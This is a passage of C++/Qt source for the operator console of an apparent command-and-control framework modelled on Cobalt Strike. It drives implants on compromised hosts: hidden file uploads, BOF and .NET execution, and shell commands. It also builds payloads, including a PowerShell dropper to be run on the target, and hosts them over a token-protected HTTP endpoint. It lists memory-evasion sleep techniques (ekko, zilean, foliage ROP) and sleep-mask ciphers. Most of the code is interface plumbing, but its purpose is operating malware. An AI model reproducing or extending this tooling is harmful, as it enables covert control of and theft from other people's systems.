        QStringLiteral("filesUploadOkButton"));
    connect(buttons, &QDialogButtonBox::accepted, &dialog, &QDialog::accept);

    layout->addLayout(pathRow);
    layout->addWidget(targetLabel);
    layout->addWidget(hiddenBox);
    layout->addWidget(buttons);
    updateTarget();
    pathEdit->setFocus();

    if (dialog.exec() != QDialog::Accepted) {
        return;
    }
    const QString local = pathEdit->text().trimmed();
    if (local.isEmpty()) {
        return;
    }
    const QFileInfo info(local);
    if (!info.exists() || !info.isFile()) {
        appendConsole(QStringLiteral("not a file: %1").arg(local));
        return;
    }
    // Command-bar upload always overwrites; --hidden marks the written
    // file hidden on the implant (WIRE_UPLOAD_HIDDEN).
    const QString line = hiddenBox->isChecked()
                             ? QStringLiteral("upload --hidden \"%1\" \"%2\"")
                                   .arg(local, targetFor(local))
                             : QStringLiteral("upload \"%1\" \"%2\"")
                                   .arg(local, targetFor(local));
    runCommandLine(line);
}

// Recognises a task event as belonging to a command typed into the command
// bar. `consume` removes the entry (used once, when the result renders).
bool MainWindow::matchConsoleDispatch(const QJsonObject &task, bool consume)
{
    const QString agentId = task.value(QStringLiteral("agent_id")).toString();
    const QString type = task.value(QStringLiteral("type")).toString();
    QJsonObject args = task.value(QStringLiteral("args")).toObject();
    // TimeLoop iteration tasks carry the server's args.loop tag; dispatch
    // entries never do — strip it so iterations match the command that
    // started the loop.
    args.remove(QStringLiteral("loop"));
    for (int i = 0; i < m_consoleDispatches.size(); ++i) {
        const ConsoleDispatch &dispatch = m_consoleDispatches.at(i);
        if (dispatch.agentId == agentId && dispatch.type == type &&
            dispatch.args == args) {
            if (consume) {
                m_consoleDispatches.removeAt(i);
            }
            return true;
        }
    }
    return false;
}

bool MainWindow::eventFilter(QObject *watched, QEvent *event)
{
    if (watched == m_rightTabs->tabBar()
        && (event->type() == QEvent::MouseButtonPress
            || event->type() == QEvent::MouseButtonRelease)) {
        handleTabMouse(static_cast<QMouseEvent *>(event));
        return false; // Qt handles native tab selection and reordering.
    }

    // Tab bar: right-click -> "Detach" menu item for that tab.
    if (watched == m_rightTabs->tabBar() && event->type() == QEvent::ContextMenu) {
        auto *menuEvent = static_cast<QContextMenuEvent *>(event);
        const int index = m_rightTabs->tabBar()->tabAt(menuEvent->pos());
        if (index >= 0) {
            QMenu menu(this);
            auto *detachAction = menu.addAction(
                QStringLiteral("Detach \"%1\"").arg(m_rightTabs->tabText(index)));
            detachAction->setToolTip(
                QStringLiteral("Opens in its own window; closing that window "
                               "puts the pane back"));
            connect(detachAction, &QAction::triggered, this,
                    [this, index]() { detachTabAt(index); });
            menu.exec(menuEvent->globalPos());
        }
        return true;
    }

    // Floating pane windows: re-dock the pane before the window dies.
    if (event->type() == QEvent::Close) {
        auto *widget = qobject_cast<QWidget *>(watched);
        auto it = widget ? m_detachedPanes.find(widget) : m_detachedPanes.end();
        if (it != m_detachedPanes.end()) {
            auto reattach = it.value();
            m_detachedPanes.erase(it);
            reattach(); // re-parents the pane back; then WA_DeleteOnClose
            return false; // destroys the (now empty) window
        }
    }

    // Agents table: the Delete key does what the "Delete agent" button does,
    // confirmation box included. The table itself ignores Delete (its cells
    // are not editable), so nothing is consumed before we get here.
    if (watched == m_agentsTable->viewport() && event->type() == QEvent::KeyPress) {
        auto *key = static_cast<QKeyEvent *>(event);
        if (key->key() == Qt::Key_Delete) {
            deleteAgent();
            return true;
        }
    }

    if (watched == m_commandEdit && event->type() == QEvent::KeyPress) {
        auto *key = static_cast<QKeyEvent *>(event);
        if (key->key() == Qt::Key_Up && !m_commandHistory.isEmpty()) {
            if (m_historyPos < 0) {
                m_historyPos = 0; // fresh line -> newest entry
            } else if (m_historyPos + 1 < m_commandHistory.size()) {
                m_historyPos++; // walk toward older entries
            }
            m_commandEdit->setText(m_commandHistory.at(m_historyPos));
            m_commandEdit->setCursorPosition(m_commandEdit->text().length());
            return true;
        }
        if (key->key() == Qt::Key_Down && m_historyPos >= 0) {
            m_historyPos--;
            m_commandEdit->setText(m_historyPos >= 0
                                       ? m_commandHistory.at(m_historyPos)
                                       : QString());
            m_commandEdit->setCursorPosition(m_commandEdit->text().length());
            return true;
        }
        if (key->key() == Qt::Key_Tab) {
            const QString text = m_commandEdit->text();
            const int space = text.indexOf(QLatin1Char(' '));
            const QString prefix = space < 0 ? text : text.left(space);

            // "bof <TAB>": complete the FIRST argument - a stored BOF name
            // from the cached list (refreshed on connect, after uploads /
            // deletes and via the BOFs tab) - instead of the command word.
            // Only the first argument completes; later tokens are the BOF's
            // own args, which have no enumerable source. Numeric ids are
            // visible in the BOFs tab and rarely share a prefix with names.
            const int cur = m_commandEdit->cursorPosition();
            int argStart = cur;
            while (argStart > 0 && text.at(argStart - 1) != QLatin1Char(' ')) {
                argStart--;
            }
            const QString firstWord =
                (space < 0 ? text : text.left(space)).toLower();
            if (firstWord == QLatin1String("bof") && space >= 0 &&
                argStart == space + 1) {
                const QString token = text.mid(argStart, cur - argStart);
                QStringList matches;
                for (const QJsonValue &value : m_bofs) {
                    const QString name = value.toObject()
                                             .value(QStringLiteral("name"))
                                             .toString();
                    if (name.startsWith(token, Qt::CaseInsensitive)) {
                        matches.append(name);
                    }
                }
                matches.sort();
                const QString suffix = text.mid(cur);
                if (matches.size() == 1) {
                    // Unique candidate: fill it in, and prompt for the
                    // BOF's args with a trailing space when the line ends
                    // at the name.
                    QString replacement = matches.first();
                    if (suffix.isEmpty()) {
                        replacement += QLatin1Char(' ');
                    }
                    m_commandEdit->setText(text.left(argStart) + replacement +
                                           suffix);
                    m_commandEdit->setCursorPosition(
                        argStart + replacement.size());
                } else if (!matches.isEmpty()) {
                    // Several candidates: extend to the longest common
                    // prefix (when that helps), then list the options.
                    const QString common = longestCommonPrefix(matches);
                    if (common.size() > token.size()) {
                        QString replacement = common;
                        if (suffix.isEmpty()) {
                            replacement += QLatin1Char(' ');
                        }
                        m_commandEdit->setText(text.left(argStart) +
                                               replacement + suffix);
                        m_commandEdit->setCursorPosition(
                            argStart + replacement.size());
                    }
                    appendAgentLog(selectedAgentId(),
                                   QStringLiteral("bofs: %1")
                                       .arg(matches.join(", ")));
                }
                return true;
            }

            // "dotnet <TAB>": the same first/second-argument completion
            // as bof, one token further along - argument 1 is the mode
            // (inline | subproc), argument 2 a version-qualified stored
            // file name from the cached Dotnet list. Later tokens are the
            // file's own args, which have no enumerable source.
            if (firstWord == QLatin1String("dotnet") && space >= 0) {
                const QString between = text.mid(space + 1, argStart - space - 1);
                const QString betweenTrimmed = between.trimmed();
                const int argIndex = betweenTrimmed.isEmpty() ? 1 : 2;
                if (argIndex <= 2 && !betweenTrimmed.contains(QLatin1Char(' '))) {
                    const QString token = text.mid(argStart, cur - argStart);
                    QStringList matches;
                    if (argIndex == 1) {
                        static const char *const kDotnetModes[] = {"inline", "subproc"};
                        for (const char *mode : kDotnetModes) {
                            const QString candidate = QString::fromLatin1(mode);
                            if (candidate.startsWith(token, Qt::CaseInsensitive)) {
                                matches.append(candidate);
                            }
                        }
                    } else {
                        for (const QJsonValue &value : m_dotnets) {
                            const QJsonObject dotnet = value.toObject();
                            QString candidate = dotnet.value(QStringLiteral("name"))
                                                  .toString();
                            const QString version =
                                dotnet.value(QStringLiteral("dotnet_version")).toString();
                            if (!version.isEmpty()) {
                                candidate += QLatin1Char('@') + version;
                            }
                            if (candidate.startsWith(token, Qt::CaseInsensitive)) {
                                matches.append(candidate);
                            }
                        }
                    }
                    matches.sort();
                    const QString suffix = text.mid(cur);
                    if (matches.size() == 1) {
                        // Unique candidate: fill it in, and prompt for the
                        // next token with a trailing space when the line
                        // ends at it.
                        QString replacement = matches.first();
                        if (suffix.isEmpty()) {
                            replacement += QLatin1Char(' ');
                        }
                        m_commandEdit->setText(text.left(argStart) + replacement +
                                               suffix);
                        m_commandEdit->setCursorPosition(
                            argStart + replacement.size());
                    } else if (!matches.isEmpty()) {
                        // Several candidates: extend to the longest common
                        // prefix (when that helps), then list the options.
                        const QString common = longestCommonPrefix(matches);
                        if (common.size() > token.size()) {
                            QString replacement = common;
                            if (suffix.isEmpty()) {
                                replacement += QLatin1Char(' ');
                            }
                            m_commandEdit->setText(text.left(argStart) +
                                                   replacement + suffix);
                            m_commandEdit->setCursorPosition(
                                argStart + replacement.size());
                        }
                        appendAgentLog(
                            selectedAgentId(),
                            QStringLiteral("dotnet %1: %2")
                                .arg(argIndex == 1 ? QStringLiteral("modes")
                                                   : QStringLiteral("files"),
                                     matches.join(", ")));
                    }
                    return true;
                }
            }

            if (!prefix.isEmpty()) {
                QStringList matches;
                for (const auto &spec : commandSpecs) {
                    const QString name = QString::fromLatin1(spec.name);
                    // Sub-command rows share the parent's name; keep
                    // the option list duplicate-free.
                    if (name.startsWith(prefix, Qt::CaseInsensitive) &&
                        !matches.contains(name)) {
                        matches.append(name);
                    }
                }
                if (matches.size() == 1) {
                    m_commandEdit->setText(
                        matches.first() + (space < 0 ? QLatin1String(" ")
                                                     : text.mid(space)));
                    m_commandEdit->setCursorPosition(m_commandEdit->text().length());
                } else if (!matches.isEmpty()) {
                    // Complete the longest common prefix, then list options.
                    const QString common = longestCommonPrefix(matches);
                    if (common.size() > prefix.size()) {
                        m_commandEdit->setText(
                            common + (space < 0 ? QLatin1String(" ")
                                                : text.mid(space)));
                        m_commandEdit->setCursorPosition(m_commandEdit->text().length());
                    }
                    appendAgentLog(selectedAgentId(),
                                   QStringLiteral("commands: %1")
                                       .arg(matches.join(", ")));
                }
            }
            return true;
        }
        if (key->key() == Qt::Key_Escape) {
            m_commandEdit->clear();
            return true;
        }
    }
    return QMainWindow::eventFilter(watched, event);
}

void MainWindow::populateTasksTable(const QJsonArray &tasks)
{
    m_tasksTable->setRowCount(static_cast<int>(tasks.size()));
    int row = 0;
    for (const QJsonValue &value : tasks) {
        const QJsonObject task = value.toObject();
        const double id = task.value(QStringLiteral("id")).toDouble();

        auto *idItem = new QTableWidgetItem(QString::number(id, 'f', 0));
        idItem->setData(Qt::UserRole, QString::number(id, 'f', 0));
        m_tasksTable->setItem(row, 0, idItem);
        m_tasksTable->setItem(row, 1,
                              new QTableWidgetItem(task.value(QStringLiteral("type")).toString()));
        m_tasksTable->setItem(row, 2,
                              new QTableWidgetItem(task.value(QStringLiteral("status")).toString()));
        m_tasksTable->setItem(row, 3,
                              new QTableWidgetItem(task.value(QStringLiteral("created_at")).toString()));
        m_tasksTable->setItem(row, 4,
                              new QTableWidgetItem(task.value(QStringLiteral("completed_at")).toString()));
        row++;
    }
}

void MainWindow::onTaskRowChanged(int row, int)
{
    if (row < 0) {
        return;
    }
    QTableWidgetItem *item = m_tasksTable->item(row, 0);
    if (!item) {
        return;
    }
    m_api.getTask(item->data(Qt::UserRole).toLongLong());
}

void MainWindow::showTaskResult(const QJsonObject &task, const QJsonValue &result,
                                bool fromConsole)
{
    // Results belong to the implant that produced them.
    const QString taskAgent = task.value(QStringLiteral("agent_id")).toString();

    QString text;
    // TimeLoop iteration: attribute the output block to its iteration
    // ("[loop 3/12] shell whoami"), console view and Jobs view alike.
    QString loopHeader;
    if (loopIterationOf(task, &loopHeader)) {
        text += loopHeader + QLatin1Char('\n');
    }
    if (!fromConsole) {
        text += QStringLiteral("--- task %1 (%2) ---\n")
                    .arg(QString::number(task.value(QStringLiteral("id")).toDouble(), 'f', 0))
                    .arg(task.value(QStringLiteral("type")).toString());
    }
    if (!result.isObject()) {
        text += fromConsole
                    ? QStringLiteral("(no result)\n")
                    : QStringLiteral("status: %1 (no result yet)\n")
                          .arg(task.value(QStringLiteral("status")).toString());
        appendAgentLog(taskAgent, text);
        return;
    }

    const QJsonObject obj = result.toObject();
    const QString stdoutText = obj.value(QStringLiteral("stdout")).toString();
    const QString stderrText = obj.value(QStringLiteral("stderr")).toString();
    const int exitCode =
        obj.contains(QStringLiteral("exit_code")) &&
                !obj.value(QStringLiteral("exit_code")).isNull()
            ? obj.value(QStringLiteral("exit_code")).toInt()
            : 0;

    // enum_dir results are structured data for the Files browser; the
    // console / Jobs view gets a one-line summary instead of the raw JSON.
    QString displayStdout = stdoutText;
    if (task.value(QStringLiteral("type")).toString() ==
        QLatin1String("enum_dir")) {
        const QJsonDocument listing =
            QJsonDocument::fromJson(stdoutText.toUtf8());
        if (listing.isObject()) {
            const QJsonObject doc = listing.object();
            displayStdout =
                QStringLiteral("enum_dir: %1 %2 at %3%4\n")
                    .arg(doc.value(QStringLiteral("entries")).toArray().size())
                    .arg(doc.value(QStringLiteral("entries")).toArray().size() == 1
                             ? QStringLiteral("entry")
                             : QStringLiteral("entries"))
                    .arg(doc.value(QStringLiteral("path")).toString())
                    .arg(doc.value(QStringLiteral("truncated")).toBool()
                             ? QStringLiteral(" (truncated)")
                             : QString());
        }
    }

    if (fromConsole) {
        // Beacon console: output lands raw, exactly as typed commands
        // would print it. Non-zero exits get a marker line.
        if (!displayStdout.isEmpty()) {
            text += displayStdout;
            if (!text.endsWith(QLatin1Char('\n'))) {
                text += QLatin1Char('\n');
            }
        }
        if (!stderrText.isEmpty()) {
            text += stderrText;
            if (!text.endsWith(QLatin1Char('\n'))) {
                text += QLatin1Char('\n');
            }
        }
        if (exitCode != 0) {
            text += QStringLiteral("[exit code: %1]\n").arg(exitCode);
        }
        if (displayStdout.isEmpty() && stderrText.isEmpty() && exitCode == 0) {
            text += QStringLiteral("(no output)\n");
        }
        // A successful cd moves the beacon's working directory — remember
        // it per agent and show it in the prompt, Cobalt Strike style.
        if (task.value(QStringLiteral("type")).toString() == QLatin1String("cd") &&
            exitCode == 0) {
            const QString path =
                task.value(QStringLiteral("args")).toObject()
                    .value(QStringLiteral("path"))
                    .toString();
            if (!path.isEmpty()) {
                m_agentCwd.insert(taskAgent, path);
                if (taskAgent == m_selectedAgentId) {
                    m_commandCwd = path;
                    updateCommandPrompt();
                }
            }
        }
    } else {
        text += QStringLiteral("status: done | exit code: %1\n")
                    .arg(obj.contains(QStringLiteral("exit_code")) &&
                                 !obj.value(QStringLiteral("exit_code")).isNull()
                             ? QString::number(obj.value(QStringLiteral("exit_code")).toInt())
                             : QStringLiteral("(none)"));
        if (!displayStdout.isEmpty()) {
            text += QStringLiteral("stdout:\n%1\n").arg(displayStdout);
        }
        if (!stderrText.isEmpty()) {
            text += QStringLiteral("stderr:\n%1\n").arg(stderrText);
        }
    }

    const QString dataB64 = obj.value(QStringLiteral("data_b64")).toString();
    if (!dataB64.isEmpty()) {
        text += QStringLiteral("data_b64: %1 character(s)\n").arg(dataB64.size());
    }
    appendAgentLog(taskAgent, text);
}

// Downloads tab Save… gesture: ask for a local path (suggested from the
// download's filename) and stream the stored bytes into it. The write
// result lands via ApiClient::fileSaved (console line + status message).
void MainWindow::saveDownload(qint64 downloadId, const QString &suggestedName)
{
    const QString path = QFileDialog::getSaveFileName(
        this, QStringLiteral("Save download"), suggestedName);
    if (path.isEmpty()) {
        return;
    }
    m_api.downloadFile(downloadId, path);
}

// ------------------------------------------------------------------ payloads

void MainWindow::refreshPayloads()
{
    if (!m_api.isConfigured()) {
        return;
    }
    m_api.listPayloads();
}

void MainWindow::onPayloadsReceived(const QJsonArray &payloads)
{
    m_payloads = payloads; // cached for the inject dialog's payload picker
    updateStatusCounts();
    populatePayloadsTable(payloads);
}

void MainWindow::populatePayloadsTable(const QJsonArray &payloads)
{
    // id -> name for the Listener column. The cached listener rows are the
    // only name source; the server nulls payloads.listener_id when their
    // listener is deleted, so a null here just means "unattributed" (or a
    // stale cache — the raw id is shown as the fallback).
    QHash<QString, QString> listenerNames;
    for (const QJsonValue &value : m_listeners) {
        const QJsonObject listener = value.toObject();
        listenerNames.insert(listener.value(QStringLiteral("id")).toString(),
                             listener.value(QStringLiteral("name")).toString());
    }

    m_payloadsTable->setRowCount(static_cast<int>(payloads.size()));
    int row = 0;
    for (const QJsonValue &value : payloads) {
        const QJsonObject payload = value.toObject();
        const qint64 id = static_cast<qint64>(payload.value(QStringLiteral("id")).toDouble());

        auto *idItem = new QTableWidgetItem(QString::number(id));
        idItem->setData(Qt::UserRole, QString::number(id));
        // The full record rides along so Download/Delete need no extra fetch.
        idItem->setData(Qt::UserRole + 1, QVariant::fromValue(payload));
        m_payloadsTable->setItem(row, 0, idItem);

        const QJsonValue listenerId = payload.value(QStringLiteral("listener_id"));
        const QString listenerIdStr =
            listenerId.isNull() || listenerId.isUndefined() ? QString() : listenerId.toString();
        const QString listenerText = listenerIdStr.isEmpty()
                                         ? QStringLiteral("-")
                                         : listenerNames.value(listenerIdStr, listenerIdStr);
        auto *listenerItem = new QTableWidgetItem(listenerText);
        if (!listenerIdStr.isEmpty() && !listenerNames.contains(listenerIdStr)) {
            // Listener gone from the cache: surface the endpoint snapshot so
            // the row still says where the implant calls back to.
            listenerItem->setToolTip(QStringLiteral("listener not in cache (%1:%2)")
                                         .arg(payload.value(QStringLiteral("host")).toString())
                                         .arg(QString::number(
                                             payload.value(QStringLiteral("port")).toDouble(),
                                             'f', 0)));
        }
        m_payloadsTable->setItem(row, 1, listenerItem);

        // agent_id stays null until an implant checks in with this payload.
        const QJsonValue agentId = payload.value(QStringLiteral("agent_id"));
        m_payloadsTable->setItem(row, 2,
                                 new QTableWidgetItem(agentId.isNull() || agentId.isUndefined()
                                                          ? QStringLiteral("-")
                                                          : agentId.toString()));
        m_payloadsTable->setItem(row, 3,
                                 new QTableWidgetItem(payload.value(QStringLiteral("artifact")).toString()));
        m_payloadsTable->setItem(row, 4,
                                 new QTableWidgetItem(payload.value(QStringLiteral("arch")).toString()));
        m_payloadsTable->setItem(row, 5,
                                 new QTableWidgetItem(payload.value(QStringLiteral("host")).toString()));
        // kill_date is null unless the build asked for one.
        const QJsonValue killDate = payload.value(QStringLiteral("kill_date"));
        m_payloadsTable->setItem(row, 6,
                                 new QTableWidgetItem(killDate.isNull() || killDate.isUndefined()
                                                          ? QStringLiteral("-")
                                                          : killDate.toString()));
        m_payloadsTable->setItem(row, 7,
                                 new QTableWidgetItem(payload.value(QStringLiteral("status")).toString()));
        m_payloadsTable->setItem(
            row, 8,
            new QTableWidgetItem(QString::number(payload.value(QStringLiteral("size")).toDouble(), 'f', 0)));
        m_payloadsTable->setItem(row, 9,
                                 new QTableWidgetItem(payload.value(QStringLiteral("created_at")).toString()));
        row++;
    }
}

void MainWindow::generatePayload(const QString &preselectListenerId)
{
    if (!requireConnection(statusMessageSink(), m_api.isConfigured())) {
        return;
    }
    if (m_listeners.isEmpty()) {
        showStatusMessage(
            QStringLiteral("no listeners — add one in the Listeners tab"),
            kStatusNoticeMs);
        return;
    }
    PayloadGeneratorDialog dialog(m_listeners, preselectListenerId, this);
    if (dialog.exec() != QDialog::Accepted) {
        return;
    }
    const QString listenerId = dialog.selectedListenerId();
    m_api.generatePayload(listenerId, dialog.options());
    showStatusMessage(
        QStringLiteral("building payload via listener %1...").arg(listenerId),
        kStatusNoticeMs);
}

void MainWindow::downloadPayload()
{
    const QJsonObject payload = selectedPayload();
    if (!requireSelection(statusMessageSink(), !payload.isEmpty(),
                          QStringLiteral("a payload"))) {
        return;
    }
    const QString status = payload.value(QStringLiteral("status")).toString();
    if (status != QLatin1String("ready")) {
        showStatusMessage(QStringLiteral("payload not downloadable: %1").arg(status),
                          kStatusNoticeMs);
        return;
    }
    const QString suggested = payload.value(QStringLiteral("name")).toString();
    const QString path =
        QFileDialog::getSaveFileName(this, QStringLiteral("Save payload"), suggested);
    if (path.isEmpty()) {
        return;
    }
    const qint64 id = payload.value(QStringLiteral("id")).toVariant().toLongLong();
    m_api.downloadPayload(id, path);
}

void MainWindow::deletePayload()
{
    const QJsonObject payload = selectedPayload();
    if (!requireSelection(statusMessageSink(), !payload.isEmpty(),
                          QStringLiteral("a payload"))) {
        return;
    }
    const qint64 id = payload.value(QStringLiteral("id")).toVariant().toLongLong();
    if (confirmDestructive(this, QStringLiteral("Delete payload"),
                           QStringLiteral("Delete payload %1 and its build files?")
                               .arg(id))) {
        m_api.deletePayload(id);
    }
}

// ---------------------------------------------------------------- hosting
//
// Payload hosting (docs/protocol.md "Payload hosting"): a second HTTP
// surface on the server that serves built artifacts by id. The settings
// (enabled/bind/port/path/token + the live socket state) arrive via the
// settings API and the hosting_updated hub event; both feed the same
// cache, which the status label and the URL actions read.

// The host a payload fetch would actually connect to: a concrete bind
// address is reachable as-is; a wildcard bind (0.0.0.0 / ::) means "any
// interface", so the host this client connected to is the best guess.
static QString hostingReachableHost(const QJsonObject &hosting, const QString &connectedHost)
{
    const QString bind = hosting.value(QStringLiteral("bind")).toString().trimmed();
    if (bind.isEmpty() || bind == QLatin1String("0.0.0.0") || bind == QLatin1String("::")) {
        return connectedHost.isEmpty() ? QStringLiteral("server") : connectedHost;
    }
    return bind;
}

void MainWindow::configureHosting()
{
    if (!requireConnection(statusMessageSink(), m_api.isConfigured())) {
        return;
    }
    HostingDialog dialog(this);
    dialog.setHosting(m_hosting, m_host);
    if (dialog.exec() == QDialog::Accepted) {
        m_api.updateHosting(dialog.fields());
    }
}

void MainWindow::copyHostingUrl()
{
    const QJsonObject payload = selectedPayload();
    if (!requireSelection(statusMessageSink(), !payload.isEmpty(),
                          QStringLiteral("a payload"))) {
        return;
    }
    if (m_hosting.isEmpty()) {
        // Settings not loaded yet (fetch in flight or failed): pull them
        // so the retry works once the status label fills in.
        m_api.fetchHosting();
        showStatusMessage(QStringLiteral("hosting settings not loaded — refetching"),
                          kStatusNoticeMs);
        return;
    }
    QString url = QStringLiteral("http://%1:%2%3?payload_id=%4")
                      .arg(hostingReachableHost(m_hosting, m_host))
                      .arg(m_hosting.value(QStringLiteral("port")).toInt())
                      .arg(m_hosting.value(QStringLiteral("path")).toString())
                      .arg(QString::number(payload.value(QStringLiteral("id")).toDouble(),
                                           'f', 0));
    const QString token = m_hosting.value(QStringLiteral("token")).toString();
    if (!token.isEmpty()) {
        url += QStringLiteral("&token=") + token;
    }
    QApplication::clipboard()->setText(url);
    notifyHostingUrlCopied(url);
}

void MainWindow::onHostingUpdated(const QJsonObject &hosting)
{
    applyHostingUpdate(hosting, true);
}

void MainWindow::applyHostingUpdate(const QJsonObject &hosting, bool announce)
{
    if (hosting.isEmpty()) {
        return;
    }
    m_hosting = hosting;
    updateHostingStatusLabel();
    if (!announce) {
        return;
    }
    // Log lines name the endpoint the socket is/was bound to (the fetch
    // URL lives in the status label tooltip / Copy hosting URL); an
    // empty bind falls back to the connected host.
    const QString bind = hosting.value(QStringLiteral("bind")).toString().trimmed();
    const QString endpoint = bind.isEmpty() ? hostingReachableHost(hosting, m_host) : bind;
    const int port = hosting.value(QStringLiteral("port")).toInt();

    const QString bindError = hosting.value(QStringLiteral("bind_error")).toString();
    if (!bindError.isEmpty()) {
        notifyHostingBindError(endpoint, port, bindError);
        return;
    }
    if (hosting.value(QStringLiteral("enabled")).toBool()) {
        appendConsole(QStringLiteral("payload hosting on — %1:%2%3")
                          .arg(endpoint)
                          .arg(port)
                          .arg(hosting.value(QStringLiteral("path")).toString()));
    } else {
        appendConsole(QStringLiteral("payload hosting off — was bound to %1:%2")
                          .arg(endpoint)
                          .arg(port));
    }
}

void MainWindow::updateHostingStatusLabel()
{
    // Status-bar twin: "| PldSrv: On" next to the connection label.
    // Shown only while hosting is actually serving — a bind failure is
    // reported through the Payloads-tab label below. The full endpoint
    // remains available in the tooltip.
    if (m_hostingServerLabel) {
        // The enabled setting only describes the desired state. The
        // server's listening flag is the live socket state: bound and
        // accepting requests.
        const bool serving = !m_hosting.isEmpty()
            && m_hosting.value(QStringLiteral("listening")).toBool();
        if (serving) {
            const int port = m_hosting.value(QStringLiteral("port")).toInt();
            const QString path = m_hosting.value(QStringLiteral("path")).toString();
            m_hostingServerLabel->setText(QStringLiteral("| PldSrv: On"));
            m_hostingServerLabel->setToolTip(
                QStringLiteral("Payload hosting: http://%1:%2%3?payload_id=<id>")
                    .arg(hostingReachableHost(m_hosting, m_host))
                    .arg(port)
                    .arg(path));
            m_hostingServerLabel->show();
        } else {
            m_hostingServerLabel->hide();
            m_hostingServerLabel->setToolTip(QString());
        }
        updateStatusMessageLayout();
    }
    if (!m_hostingStatusLabel) {
        return;
    }
    if (m_hosting.isEmpty()) {
        m_hostingStatusLabel->setText(QString());
        m_hostingStatusLabel->setToolTip(QString());
        return;
    }
    const QString bindError = m_hosting.value(QStringLiteral("bind_error")).toString();
    if (!bindError.isEmpty()) {
        m_hostingStatusLabel->setText(QStringLiteral("hosting: bind error"));
        m_hostingStatusLabel->setToolTip(bindError);
        return;
    }
    if (m_hosting.value(QStringLiteral("enabled")).toBool()) {
        const int port = m_hosting.value(QStringLiteral("port")).toInt();
        const QString path = m_hosting.value(QStringLiteral("path")).toString();
        // The label shows the configured bind address so a change is
        // visible at a glance; the tooltip carries the URL a fetch
        // would actually use (wildcard binds fall back to the
        // connected host — see hostingReachableHost).
        const QString bind = m_hosting.value(QStringLiteral("bind")).toString().trimmed();
        const QString labelHost = bind.isEmpty()
            ? (m_host.isEmpty() ? QStringLiteral("server") : m_host)
            : bind;
        m_hostingStatusLabel->setText(
            QStringLiteral("hosting: on — %1:%2%3").arg(labelHost).arg(port).arg(path));
        QString tip = QStringLiteral("http://%1:%2%3?payload_id=<id>")
                          .arg(hostingReachableHost(m_hosting, m_host))
                          .arg(port)
                          .arg(path);
        const QString token = m_hosting.value(QStringLiteral("token")).toString();
        if (!token.isEmpty()) {
            tip += QStringLiteral("&token=") + token;
        }
        m_hostingStatusLabel->setToolTip(tip);
    } else {
        m_hostingStatusLabel->setText(QStringLiteral("hosting: off"));
        m_hostingStatusLabel->setToolTip(
            QStringLiteral("payload hosting is off (Payload hosting...)"));
    }
}

QJsonObject MainWindow::selectedPayload() const
{
    if (!m_payloadsTable || m_payloadsTable->currentRow() < 0) {
        return {};
    }
    QTableWidgetItem *item = m_payloadsTable->item(m_payloadsTable->currentRow(), 0);
    if (!item) {
        return {};
    }
    return item->data(Qt::UserRole + 1).toJsonObject();
}

void MainWindow::onPayloadRowChanged(int row, int)
{
    if (row < 0) {
        return;
    }
    const QJsonObject payload = selectedPayload();
    if (payload.isEmpty()) {
        return;
    }
    const QString status = payload.value(QStringLiteral("status")).toString();
    if (status == QLatin1String("failed")) {
        const QString log = payload.value(QStringLiteral("log")).toString();
        if (!log.isEmpty()) {
            appendConsole(QStringLiteral("build log for payload %1 (tail):\n%2")
                              .arg(QString::number(payload.value(QStringLiteral("id")).toDouble(),
                                                   'f', 0))
                              .arg(log));
        }
    } else if (status == QLatin1String("ready") &&
               payload.value(QStringLiteral("artifact")).toString() ==
                   QLatin1String("ps1")) {
        appendConsole(QStringLiteral("ps1 dropper ready — download it and run it on "
                                     "the target (the implant is embedded in the "
                                     "script)"));
    }
}

// Right-click menu on the payloads table. Cobalt Strike style: the menu
// applies to the row under the cursor — select it first, then offer the
// full-details dialog plus Download/Delete (the toolbar buttons' actions).
void MainWindow::showPayloadsMenu(const QPoint &pos)
{
    QTableWidgetItem *item = m_payloadsTable->itemAt(pos);
    if (!item) {
        return;
    }
    m_payloadsTable->setCurrentCell(item->row(), 0);

    QMenu menu(this);
    auto *detailsAction = menu.addAction(QStringLiteral("Show full details"));
    detailsAction->setToolTip(QStringLiteral(
        "The complete build record: sleep technique/mask, transport, "
        "kill date, debug flag, build log..."));
    connect(detailsAction, &QAction::triggered, this,
            [this]() { showPayloadDetails(selectedPayload()); });
    menu.addSeparator();
    auto *downloadAction = menu.addAction(QStringLiteral("Download"));
    connect(downloadAction, &QAction::triggered, this,
            &MainWindow::downloadPayload);
    auto *hostingUrlAction = menu.addAction(QStringLiteral("Copy hosting URL"));
    hostingUrlAction->setToolTip(QStringLiteral(
        "The payload-hosting URL for this payload (the server's second "
        "HTTP surface — see the Payload hosting... button)"));
    connect(hostingUrlAction, &QAction::triggered, this,
            &MainWindow::copyHostingUrl);
    auto *deleteAction = menu.addAction(QStringLiteral("Delete"));
    connect(deleteAction, &QAction::triggered, this,
            &MainWindow::deletePayload);
    menu.exec(m_payloadsTable->viewport()->mapToGlobal(pos));
}

// The "Show full details" dialog: the payload's complete record. The
// table shows only the ten most useful columns, so everything else the
// build carries — sleep technique/mask, transport snapshot, debug flag,
// kill date, the failed build's compiler log — surfaces here.
void MainWindow::showPayloadDetails(const QJsonObject &payload)
{
    if (!requireSelection(statusMessageSink(), !payload.isEmpty(),
                          QStringLiteral("a payload"))) {
        return;
    }
    const qint64 id = payload.value(QStringLiteral("id")).toVariant().toLongLong();

    QDialog dialog(this);
    frameDialog(&dialog, QStringLiteral("Payload %1 — full details").arg(id));

    // Descriptions mirroring the Generate dialog's combo labels, so the
    // details read the same way the build options were picked.
    static const QHash<QString, QString> kSleepTechLabels = {
        {QStringLiteral("win32"), QStringLiteral("win32 — Sleep()")},
        {QStringLiteral("nt"), QStringLiteral("nt — NtDelayExecution (ntdll)")},
        {QStringLiteral("sys"), QStringLiteral("sys — RtlGenSystemSleep (advapi32)")},
        {QStringLiteral("ekko"), QStringLiteral("ekko — ROP on a timer queue (x64)")},
        {QStringLiteral("zilean"), QStringLiteral("zilean — ROP on registered waits (x64)")},
        {QStringLiteral("foliage"), QStringLiteral("foliage — ROP on queued APCs (x64)")},
    };
    static const QHash<QString, QString> kSleepMaskLabels = {
        {QStringLiteral("none"), QStringLiteral("none — image stays readable")},
        {QStringLiteral("xor"), QStringLiteral("xor — single-byte XOR")},
        {QStringLiteral("rc4"), QStringLiteral("rc4 — SystemFunction032, fresh key per sleep")},
        {QStringLiteral("aes"), QStringLiteral("aes — AES-256-CTR, fresh key per sleep")},
        {QStringLiteral("chacha20"), QStringLiteral("chacha20 — RFC 8439 stream, fresh key per sleep")},
        {QStringLiteral("salsa20"), QStringLiteral("salsa20 — 256-bit key stream, fresh key per sleep")},
    };
    // Human-readable size (the Downloads tab's formatting); the exact
